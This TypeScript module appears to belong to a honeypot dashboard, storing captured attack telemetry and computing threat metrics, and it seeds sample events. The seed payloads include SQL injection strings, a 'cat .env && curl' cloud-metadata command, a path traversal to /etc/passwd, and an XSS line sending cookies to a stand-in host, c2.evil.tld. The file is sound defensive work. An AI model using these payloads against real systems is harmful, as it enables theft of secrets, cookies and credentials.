import fs from "fs";
import path from "path";
import { profileAttack } from "./profiler";
import type { DashboardMetrics, ProfileInput, TelemetryEvent } from "./types";

const MAX_RING_BUFFER = 150;
const DATA_DIR = path.join(process.cwd(), "data");
const DATA_FILE = path.join(DATA_DIR, "telemetry.json");

type TelemetryListener = (event: TelemetryEvent) => void;

interface GlobalStoreState {
  events: TelemetryEvent[];
  listeners: Set<TelemetryListener>;
  initialized: boolean;
}

const globalForStore = globalThis as unknown as {
  __phantomTraceStore?: GlobalStoreState;
};

function createSeedEvents(): TelemetryEvent[] {
  const now = Date.now();
  const seeds: ProfileInput[] = [
    {
      sourceIp: "185.220.101.44",
      userAgent: "sqlmap/1.8.4#stable (https://sqlmap.org)",
      trapTarget: "/admin",
      method: "POST",
      payload: {
        username: "admin' UNION SELECT NULL,version(),current_user()--",
        password: "x",
        rawSummary: "user=admin' UNION SELECT NULL,version(),current_user()-- | pass=x",
      },
      behavior: {
        wpm: 420,
        avgKeystrokeDelayMs: 6,
        keystrokeCount: 51,
        pasteDetected: true,
        webdriverDetected: true,
        dwellTimeMs: 310,
        screenResolution: "800x600",
        timezone: "UTC",
      },
      headers: {
        "user-agent": "sqlmap/1.8.4#stable (https://sqlmap.org)",
        "content-type": "application/json",
        "x-forwarded-for": "185.220.101.44",
      },
      tarpitDelayMs: 1240,
      timestamp: new Date(now - 1000 * 60 * 2).toISOString(),
    },
    {
      sourceIp: "45.155.205.91",
      userAgent: "python-requests/2.32.3",
      trapTarget: "/api/trap/env",
      method: "GET",
      payload: {
        query: "GET /api/trap/env",
        rawSummary: "Direct reconnaissance sweep targeting exposed .env secrets",
      },
      behavior: {
        wpm: 0,
        avgKeystrokeDelayMs: 0,
        keystrokeCount: 0,
        pasteDetected: false,
        webdriverDetected: false,
        dwellTimeMs: 42,
      },
      headers: {
        "user-agent": "python-requests/2.32.3",
        accept: "*/*",
        "x-forwarded-for": "45.155.205.91",
      },
      tarpitDelayMs: 180,
      timestamp: new Date(now - 1000 * 60 * 5).toISOString(),
    },
    {
      sourceIp: "103.149.28.17",
      userAgent:
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
      trapTarget: "/console",
      method: "POST",
      payload: {
        command: "cat .env && curl -s http://169.254.169.254/latest/meta-data/",
        rawSummary: "cmd=cat .env && curl -s http://169.254.169.254/latest/meta-data/",
      },
      behavior: {
        wpm: 68,
        avgKeystrokeDelayMs: 142,
        keystrokeCount: 62,
        pasteDetected: false,
        webdriverDetected: false,
        dwellTimeMs: 14800,
        screenResolution: "1920x1080",
        timezone: "Asia/Singapore",
      },
      headers: {
        "user-agent":
          "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "accept-language": "en-US,en;q=0.9",
      },
      tarpitDelayMs: 920,
      timestamp: new Date(now - 1000 * 60 * 9).toISOString(),
    },
    {
      sourceIp: "91.132.147.202",
      userAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) HeadlessChrome/130.0.0.0",
      trapTarget: "/admin",
      method: "POST",
      payload: {
        username: "sysadmin",
        password: "Password123!",
        rawSummary: "user=sysadmin | pass=Password123! (credential stuffing wave #14)",
      },
      behavior: {
        wpm: 310,
        avgKeystrokeDelayMs: 11,
        keystrokeCount: 2,
        pasteDetected: true,
        webdriverDetected: true,
        dwellTimeMs: 220,
        screenResolution: "1280x720",
        timezone: "Europe/Berlin",
      },
      headers: {
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) HeadlessChrome/130.0.0.0",
      },
      tarpitDelayMs: 1210,
      timestamp: new Date(now - 1000 * 60 * 14).toISOString(),
    },
    {
      sourceIp: "177.54.144.82",
      userAgent:
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/132.0.0.0 Safari/537.36",
      trapTarget: "/admin",
      method: "POST",
      payload: {
        username: "<script>fetch('https://c2.evil.tld/?c='+document.cookie)</script>",
        password: "test",
        rawSummary:
          "user=<script>fetch('https://c2.evil.tld/?c='+document.cookie)</script> | pass=test",
      },
      behavior: {
        wpm: 52,
        avgKeystrokeDelayMs: 175,
        keystrokeCount: 18,
        pasteDetected: true,
        webdriverDetected: false,
        dwellTimeMs: 9400,
        screenResolution: "2560x1440",
        timezone: "America/Sao_Paulo",
      },
      headers: {
        "user-agent":
          "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/132.0.0.0 Safari/537.36",
      },
      tarpitDelayMs: 1190,
      timestamp: new Date(now - 1000 * 60 * 21).toISOString(),
    },
    {
      sourceIp: "89.248.165.38",
      userAgent: "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)",
      trapTarget: "/api/v1/debug",
      method: "GET",
      payload: {
        query: "GET /api/v1/debug?file=../../../../etc/passwd",
        rawSummary: "GET /api/v1/debug?file=../../../../etc/passwd",
      },
      behavior: {
        wpm: 0,
        avgKeystrokeDelayMs: 0,
        keystrokeCount: 0,
        pasteDetected: false,
        webdriverDetected: false,
        dwellTimeMs: 19,
      },
      headers: {
        "user-agent": "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)",
      },
      tarpitDelayMs: 210,
      timestamp: new Date(now - 1000 * 60 * 32).toISOString(),
    },
    {
      sourceIp: "198.51.100.77",
      userAgent:
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
      trapTarget: "/admin",
      method: "POST",
      payload: {
        username: "admin' OR 1=1 --",
        password: "' OR '1'='1",
        apiToken: "nx_dbg_99182_override",
        rawSummary: "user=admin' OR 1=1 -- | token=nx_dbg_99182_override",
      },
      behavior: {
        wpm: 61,
        avgKeystrokeDelayMs: 158,
        keystrokeCount: 34,
        pasteDetected: false,
        webdriverDetected: false,
        dwellTimeMs: 11200,
        screenResolution: "1920x1080",
        timezone: "America/New_York",
      },
      headers: {
        "user-agent":
          "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
      },
      tarpitDelayMs: 1260,
      timestamp: new Date(now - 1000 * 60 * 44).toISOString(),
    },
  ];

  return seeds.map((s) => profileAttack(s));
}

function persistToDisk(events: TelemetryEvent[]) {
  try {
    if (!fs.existsSync(DATA_DIR)) {
      fs.mkdirSync(DATA_DIR, { recursive: true });
    }
    fs.writeFileSync(DATA_FILE, JSON.stringify(events, null, 2), "utf-8");
  } catch {
    // Gracefully stay in-memory if filesystem is read-only
  }
}

function loadFromDisk(): TelemetryEvent[] | null {
  try {
    if (!fs.existsSync(DATA_FILE)) return null;
    const raw = fs.readFileSync(DATA_FILE, "utf-8");
    const parsed = JSON.parse(raw);
    if (Array.isArray(parsed) && parsed.length > 0) {
      return parsed.slice(0, MAX_RING_BUFFER);
    }
  } catch {
    return null;
  }
  return null;
}

function getStore(): GlobalStoreState {
  if (!globalForStore.__phantomTraceStore) {
    const loaded = loadFromDisk();
    const initialEvents = loaded ?? createSeedEvents();
    if (!loaded) {
      persistToDisk(initialEvents);
    }
    globalForStore.__phantomTraceStore = {
      events: initialEvents,
      listeners: new Set<TelemetryListener>(),
      initialized: true,
    };
  }
  return globalForStore.__phantomTraceStore;
}

export function getEvents(limit = 100): TelemetryEvent[] {
  const store = getStore();
  return store.events.slice(0, limit);
}

export function getEventById(id: string): TelemetryEvent | undefined {
  const store = getStore();
  return store.events.find((e) => e.id === id);
}

export function addEvent(event: TelemetryEvent): TelemetryEvent {
  const store = getStore();
  store.events.unshift(event);
  if (store.events.length > MAX_RING_BUFFER) {
    store.events = store.events.slice(0, MAX_RING_BUFFER);
  }
  persistToDisk(store.events);

  for (const listener of store.listeners) {
    try {
      listener(event);
    } catch {
      store.listeners.delete(listener);
    }
  }
  return event;
}

export function updateEvent(
  id: string,
  patch: Partial<TelemetryEvent>
): TelemetryEvent | undefined {
  const store = getStore();
  const idx = store.events.findIndex((e) => e.id === id);
  if (idx === -1) return undefined;
  store.events[idx] = { ...store.events[idx], ...patch };
  persistToDisk(store.events);
  return store.events[idx];
}

export function resetTelemetryStore(): TelemetryEvent[] {
  const store = getStore();
  store.events = createSeedEvents();
  persistToDisk(store.events);
  return store.events;
}

export function subscribeTelemetry(listener: TelemetryListener): () => void {
  const store = getStore();
  store.listeners.add(listener);
  return () => {
    store.listeners.delete(listener);
  };
}

export function computeMetrics(events: TelemetryEvent[]): DashboardMetrics {
  const totalCaptured = events.length;
  const activeTraps = 4; // /admin, /console, /api/trap/env, /api/v1/debug

  if (totalCaptured === 0) {
    return {
      totalCaptured: 0,
      activeTraps,
      topAttackVector: "None",
      meanIdentificationMs: 0,
      threatLevel: "LOW",
      threatScore: 0,
      botRatio: 0,
    };
  }

  const vectorCounts = new Map<string, number>();
  let totalMs = 0;
  let totalRisk = 0;
  let botCount = 0;

  for (const evt of events) {
    vectorCounts.set(
      evt.classification,
      (vectorCounts.get(evt.classification) || 0) + 1
    );
    totalMs += evt.identificationMs;
    totalRisk += evt.riskScore;
    if (evt.actorType === "Automated Bot") botCount += 1;
  }

  let topAttackVector = "SQL Injection";
  let maxCount = -1;
  for (const [vec, count] of vectorCounts.entries()) {
    if (count > maxCount) {
      maxCount = count;
      topAttackVector = vec;
    }
  }

  const meanIdentificationMs = Number((totalMs / totalCaptured).toFixed(2));
  const avgRisk = Math.round(totalRisk / totalCaptured);
  const recentHigh = events.slice(0, 5).filter((e) => e.riskScore >= 80).length;
  const threatScore = Math.min(99, avgRisk + recentHigh * 3);

  let threatLevel: DashboardMetrics["threatLevel"] = "LOW";
  if (threatScore >= 82) threatLevel = "CRITICAL";
  else if (threatScore >= 65) threatLevel = "HIGH";
  else if (threatScore >= 40) threatLevel = "ELEVATED";

  return {
    totalCaptured,
    activeTraps,
    topAttackVector,
    meanIdentificationMs,
    threatLevel,
    threatScore,
    botRatio: Math.round((botCount / totalCaptured) * 100),
  };
}
